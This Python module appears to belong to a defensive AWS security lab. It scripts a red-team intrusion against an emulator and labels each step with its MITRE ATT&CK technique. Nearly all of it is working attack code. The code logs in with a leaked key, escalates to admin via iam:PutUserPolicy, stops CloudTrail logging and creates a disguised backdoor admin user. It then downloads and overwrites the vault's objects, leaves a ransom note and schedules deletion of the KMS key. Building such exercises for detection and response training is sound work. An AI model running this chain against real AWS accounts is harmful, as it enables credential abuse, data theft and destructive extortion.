"""Loki: the trickster. A scripted, realistic AWS intrusion (red team).

In the myth, Loki can't harm Baldr himself, so he puts a mistletoe dart in the
hand of blind Höðr and guides his aim. Here, Loki can't reach Baldr's vault
himself, so he uses Höðr's leaked access key, and the "mistletoe" is one
over-broad permission on Höðr's hand-made user: iam:PutUserPolicy on "*".

Every step is a real AWS API call against the emulator, evaluated by IAM, and
recorded by Ratatoskr. Each step is labelled with its MITRE ATT&CK technique.
"""

from __future__ import annotations

import json
import os

from botocore.exceptions import ClientError

from . import realm

BACKDOOR_USER = "svc-backup-sync"  # named to blend in
MISTLETOE = "mistletoe"
RANSOM_NOTE = "README-RESTORE-YOUR-FILES.txt"


def _try(fn) -> str:
    try:
        fn()
        return "ok"
    except ClientError as e:
        return e.response["Error"]["Code"]


def attack(endpoint: str, hodr_key: realm.Actor, trail_name: str = realm.TRAIL_NAME,
           kms_key_id: str | None = None, bucket: str = realm.VAULT_BUCKET) -> dict:
    steps: list[dict] = []

    def step(technique: str, tactic: str, what: str, result: str):
        steps.append({"technique": technique, "tactic": tactic, "what": what, "result": result, "at": realm.iso()})

    as_hodr = lambda svc: realm.client(svc, hodr_key, endpoint)  # noqa: E731

    # 1. Initial access: the key was committed to a public dotfiles repo.
    who = as_hodr("sts").get_caller_identity()["Arn"]
    step("T1078.004", "Initial Access", f"Logged in with Höðr's leaked access key from {realm.IP_LOKI} ({who})", "ok")

    # 2. Discovery: what can this key do? Several calls fail, which is noisy.
    probes = {
        "s3:ListBuckets": lambda: as_hodr("s3").list_buckets(),
        "iam:ListUsers": lambda: as_hodr("iam").list_users(),
        "iam:ListUserPolicies(hodr)": lambda: as_hodr("iam").list_user_policies(UserName="hodr"),
        "iam:GetUserPolicy(hodr)": lambda: as_hodr("iam").get_user_policy(UserName="hodr", PolicyName="legacy-ops"),
        "ec2:DescribeInstances": lambda: as_hodr("ec2").describe_instances(),
        "kms:ListKeys": lambda: as_hodr("kms").list_keys(),
        "cloudtrail:DescribeTrails": lambda: as_hodr("cloudtrail").describe_trails(),
        "s3:ListObjects(vault)": lambda: as_hodr("s3").list_objects_v2(Bucket=bucket),
    }
    results = {name: _try(fn) for name, fn in probes.items()}
    denied = [n for n, r in results.items() if r != "ok"]
    step("T1580", "Discovery", f"Enumerated {len(probes)} APIs; {len(denied)} denied ({', '.join(denied)})",
         "found the mistletoe: iam:PutUserPolicy on '*'")

    # 3. Privilege escalation: write himself an admin policy.
    as_hodr("iam").put_user_policy(UserName="hodr", PolicyName=MISTLETOE, PolicyDocument=json.dumps(
        {"Version": "2012-10-17", "Statement": [{"Effect": "Allow", "Action": "*", "Resource": "*"}]}))
    step("T1098.003", "Privilege Escalation", f"Put inline policy '{MISTLETOE}' (Action * on *) on hodr", "now admin")

    # 4. Defense evasion: silence the account's audit trail.
    as_hodr("cloudtrail").stop_logging(Name=trail_name)
    step("T1562.008", "Defense Evasion", f"StopLogging on {trail_name}", "account trail stopped (Ratatoskr still records)")

    # 5. Persistence: a backdoor user with its own admin key.
    iam = as_hodr("iam")
    iam.create_user(UserName=BACKDOOR_USER)
    iam.attach_user_policy(UserName=BACKDOOR_USER, PolicyArn="arn:aws:iam::aws:policy/AdministratorAccess")
    k = iam.create_access_key(UserName=BACKDOOR_USER)["AccessKey"]
    backdoor = realm.Actor(BACKDOOR_USER, k["AccessKeyId"], k["SecretAccessKey"], realm.IP_LOKI, realm.UA_LOKI)
    step("T1136.003", "Persistence", f"Created user {BACKDOOR_USER} with AdministratorAccess and an access key", "backdoor ready")

    # 6. Collection / exfiltration with the backdoor key.
    s3 = realm.client("s3", backdoor, endpoint)
    keys = [o["Key"] for o in s3.list_objects_v2(Bucket=bucket).get("Contents", [])]
    stolen = 0
    for key in keys:
        s3.get_object(Bucket=bucket, Key=key)["Body"].read()
        stolen += 1
    step("T1530", "Collection", f"Downloaded {stolen} objects from {bucket}", f"{stolen} customer records stolen")

    # 7. Impact: "encrypt" every object in place, leave a note, and try to make
    #    recovery impossible by scheduling deletion of the KMS key.
    for key in keys:
        s3.put_object(Bucket=bucket, Key=key, Body=b"LOKI-ENCRYPTED:" + os.urandom(64))
    s3.put_object(Bucket=bucket, Key=RANSOM_NOTE, Body=b"Your files are encrypted. Pay 5 BTC to get them back. - L")
    step("T1486", "Impact", f"Overwrote {len(keys)} objects with ciphertext and left {RANSOM_NOTE}", "vault encrypted")
    if kms_key_id:
        realm.client("kms", backdoor, endpoint).schedule_key_deletion(KeyId=kms_key_id, PendingWindowInDays=7)
        step("T1485", "Impact", "ScheduleKeyDeletion on the vault's KMS key (7 days)", "key pending deletion")

    return {
        "attacker_ip": realm.IP_LOKI,
        "steps": steps,
        "objects_touched": keys,
        "credentials": [
            {"user": "hodr", "access_key": hodr_key.access_key, "secret": hodr_key.secret_key},
            {"user": BACKDOOR_USER, "access_key": backdoor.access_key, "secret": backdoor.secret_key},
        ],
    }


def retry(endpoint: str, credentials: list[dict], bucket: str = realm.VAULT_BUCKET) -> list[dict]:
    """After Thor acts, Loki tries every key he has again. All must be denied."""
    out = []
    for c in credentials:
        actor = realm.Actor(c["user"], c["access_key"], c["secret"], realm.IP_LOKI, realm.UA_LOKI)
        s3, iam = realm.client("s3", actor, endpoint), realm.client("iam", actor, endpoint)
        for name, fn in {
            "s3:ListObjects(vault)": lambda: s3.list_objects_v2(Bucket=bucket),
            "iam:CreateAccessKey": lambda: iam.create_access_key(UserName=actor.name),
        }.items():
            out.append({"user": c["user"], "access_key": c["access_key"], "call": name, "result": _try(fn)})  # noqa: B023 (called now)
    return out
